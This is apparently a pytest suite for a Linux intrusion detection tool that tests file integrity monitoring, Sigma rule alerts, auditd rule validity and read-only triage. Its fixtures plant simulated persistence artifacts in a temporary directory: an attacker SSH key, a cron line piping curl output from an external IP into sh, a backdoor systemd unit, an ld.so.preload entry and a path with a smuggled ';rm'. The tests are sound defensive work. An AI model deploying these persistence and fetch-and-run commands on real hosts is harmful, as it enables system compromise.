"""File integrity monitoring (v4.11): snapshots, change lines, package context, and that the lines raise the right rules."""
import json
import os
import sys

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
from linux import cybershield_linux as cs  # noqa: E402

RULES = os.path.join(os.path.dirname(__file__), "..", "rules", "sigma_rules.json")


@pytest.fixture
def tree(tmp_path):
    home = tmp_path / "home" / "mint"
    (home / ".ssh").mkdir(parents=True)
    (home / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA owner@laptop\n")
    (home / ".bash_history").write_text("ls\n" * 100)
    cron = tmp_path / "etc" / "cron.d"
    cron.mkdir(parents=True)
    (cron / "e2scrub_all").write_text("30 3 * * 0 root test -e /run/systemd/system\n")
    sysd = tmp_path / "etc" / "systemd" / "system" / "multi-user.target.wants"
    sysd.mkdir(parents=True)
    targets = (("ssh_keys", (str(home / ".ssh" / "authorized_keys"),)), ("cron", (str(cron / "*"),)),
               ("systemd", (str(sysd / "*"), str(sysd.parent / "*.service"))), ("preload", (str(tmp_path / "etc" / "ld.so.preload"),)),
               ("history", (str(home / ".bash_history"),)))
    return tmp_path, home, cron, sysd, targets


def _fire(lines):
    rules = cs.load_sigma_rules("linux", [RULES])
    return [(cs.evaluate_sigma_line(l, rules, cs.FIM_LOG) or {}).get("id") for l in lines]


def test_changes_become_lines_that_raise_the_rules(tree):
    root, home, cron, sysd, targets = tree
    old = cs.fim_snapshot(targets, attrs=())
    with open(home / ".ssh" / "authorized_keys", "a") as f:
        f.write("ssh-rsa AAAAB3 attacker@evil\n")
    (cron / "update-check").write_text("* * * * * root curl -s http://203.0.113.9/x | sh\n")
    (sysd.parent / "backdoor.service").write_text("[Service]\nExecStart=/tmp/.x\n")
    os.symlink(str(sysd.parent / "backdoor.service"), str(sysd / "backdoor.service"))
    (root / "etc" / "ld.so.preload").write_text("/usr/lib/libx.so\n")
    (home / ".bash_history").write_text("")
    lines = cs.fim_diff(old, cs.fim_snapshot(targets, attrs=()))
    fired = dict(zip([l.split("cybershield-fim: ")[1].split(" path=")[1].split(" ")[0] for l in lines], _fire(lines)))
    assert fired[str(home / ".ssh" / "authorized_keys")] == "cs-lin-013"
    assert fired[str(cron / "update-check")] == "cs-lin-014"
    assert fired[str(sysd / "backdoor.service")] == "cs-lin-015" and fired[str(sysd.parent / "backdoor.service")] == "cs-lin-015"
    assert fired[str(root / "etc" / "ld.so.preload")] == "cs-lin-016"
    assert fired[str(home / ".bash_history")] == "cs-lin-020"
    assert all(" context=interactive" in l and cs.ISO_RE.match(l) for l in lines) if hasattr(cs, "ISO_RE") else True


def test_history_growth_is_not_reported_and_package_changes_are_marked(tree):
    root, home, cron, sysd, targets = tree
    old = cs.fim_snapshot(targets, attrs=())
    with open(home / ".bash_history", "a") as f:
        f.write("whoami\n")
    (cron / "apt-compat").write_text("# from a package\n")
    lines = cs.fim_diff(old, cs.fim_snapshot(targets, attrs=()), package_context=True,
                        owned=lambda p: True)                      # shipped by a package (dpkg -S)
    assert len(lines) == 1 and "context=package-manager" in lines[0]
    assert _fire(lines) == [None]                                  # packages do not alert


def test_monitor_records_a_baseline_first_then_reports(tree, tmp_path, monkeypatch):
    root, home, cron, sysd, targets = tree
    cfg = {"vault_log": str(tmp_path / "vault" / "audit.log")}
    os.makedirs(tmp_path / "vault")
    log = tmp_path / "fim.log"
    monkeypatch.setattr(cs, "package_manager_active", lambda *a, **k: False)
    mon = cs.FileIntegrityMonitor(cfg, str(log), targets, attrs=())
    assert mon.scan(force=True) == [] and "BASELINE files=3" in log.read_text()
    assert oct(os.stat(mon.baseline_path).st_mode & 0o777) == "0o600"
    (cron / "new").write_text("x")
    assert len(mon.scan(force=True)) == 1 and mon.scan(force=True) == []
    assert json.load(open(mon.baseline_path))[str(cron / "new")]["category"] == "cron"


def test_package_manager_window(tmp_path):
    log = tmp_path / "dpkg.log"
    log.write_text("x")
    assert cs.package_manager_active(logs=[str(log)])
    os.utime(log, (1, 1))
    assert not cs.package_manager_active(logs=[str(log)])


def test_logging_service_stop_is_ignored_during_shutdown(monkeypatch):
    rules = cs.load_sigma_rules("linux", [RULES])
    line = ("type=SERVICE_STOP msg=audit(1765146600.001:4600): pid=1 uid=0 auid=4294967295 ses=4294967295 subj=unconfined "
            "msg='unit=rsyslog comm=\"systemd\" exe=\"/usr/lib/systemd/systemd\" hostname=? addr=? terminal=? res=success'")
    al = cs.evaluate_sigma_line(line, rules, "/var/log/audit/audit.log")
    assert al["id"] == "cs-lin-018" and al["skip_during_shutdown"] is True


def test_audit_rules_file_is_valid_and_matches_the_sigma_keys():
    text = open(os.path.join(os.path.dirname(__file__), "..", "linux", "audit", "cybershield.rules"), encoding="utf-8").read()
    rules = [l for l in text.splitlines() if l and not l.startswith("#")]
    assert all(l.startswith(("-w ", "-a always,exit")) for l in rules)
    assert {"cs_identity", "cs_logwipe", "cs_exec", "cs_persist"} == {l.split("-k ")[1] for l in rules}
    compiled = json.dumps(json.load(open(RULES, encoding="utf-8")))
    assert 'key=\\"cs_identity\\"' in compiled and 'key=\\"cs_logwipe\\"' in compiled


def test_triage_step3_inspects_fim_and_auditd_alerts_read_only():
    line = "2026-12-07T22:15:00.000Z oem cybershield-fim: CREATED category=cron path=/etc/cron.d/x;rm size=-->1"
    cmd = cs.inspection_commands({"id": "cs-lin-014", "details": line})
    assert "'/etc/cron.d/x;rm'" in cmd                               # the path is quoted, never run
    for rid in ("cs-lin-013", "cs-lin-014", "cs-lin-015", "cs-lin-016", "cs-lin-017", "cs-lin-018", "cs-lin-019", "cs-lin-020", "cs-lin-021"):
        c = cs.inspection_commands({"id": rid})
        assert c and not any(w in c.split() for w in ("rm", "mv", "chmod", "kill", "systemctl stop"))
    assert cs.inspection_commands({"id": "cs-lin-001"}) is None


def test_audit_rules_respect_kernel_limits():
    """Found on the author's machine (v4.12.0): two exe fields in one rule -> EINVAL, rule not loaded."""
    text = open(os.path.join(os.path.dirname(__file__), "..", "linux", "audit", "cybershield.rules"), encoding="utf-8").read()
    rules = [l for l in text.splitlines() if l.startswith("-a ")]
    assert len(rules) == 3
    for r in rules:
        fields = [f.split("=")[0].rstrip("!<>&") for f in r.split(" -F ")[1:]]
        assert fields.count("exe") <= 1 and "arch" in fields
